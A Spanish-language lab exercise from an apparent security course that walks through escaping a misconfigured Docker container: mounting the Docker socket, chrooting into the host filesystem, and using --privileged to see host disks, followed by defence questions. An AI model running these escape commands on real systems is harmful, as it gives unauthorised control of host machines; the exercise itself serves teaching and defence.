# 🏋️ Ejercicio 02: Escape de un contenedor mal configurado

**Tiempo:** 60 min · **Blanco:** un contenedor de laboratorio que tú configuras

> ⚖️ Monta la mala configuración **tú**, en tu Docker, para practicar el escape. Nunca contra infraestructura ajena.

---

## 🎯 Objetivo

Escapar al host desde un contenedor mal configurado.

## Paso 1: Monta la trampa (socket de Docker)

```bash
docker run -it -v /var/run/docker.sock:/var/run/docker.sock alpine:3.21 sh
# dentro, instala el cliente docker
apk add docker-cli
```

**Responde:**
- ¿Por qué tener el socket dentro da control del host?

## Paso 2: Escapa vía socket

```bash
docker run -v /:/host -it alpine:3.21 chroot /host sh
ls /host 2>/dev/null || ls /
```

**Responde:**
- ¿Accediste al sistema de archivos del host? ¿Qué podrías hacer ahora?

## Paso 3: Contenedor privilegiado

```bash
docker run -it --privileged alpine:3.21 sh
# dentro
fdisk -l
```

**Responde:**
- ¿Ves los discos del host? ¿Por qué `--privileged` lo permite?

## Paso 4: Capabilities

```bash
cat /proc/self/status | grep Cap
```

**Responde:**
- ¿Qué capabilities tiene el contenedor privilegiado frente al normal?

## Paso 5: Defensa

**Responde:**
- Lista tres medidas que habrían impedido cada escape.

---

## ✅ Al terminar

- [ ] Escapé vía socket de Docker
- [ ] Vi los discos con --privileged
- [ ] Entiendo las defensas

[← Enumerar](01-enumerar-contenedores.md) · [Siguiente: Nube →](03-nube.md)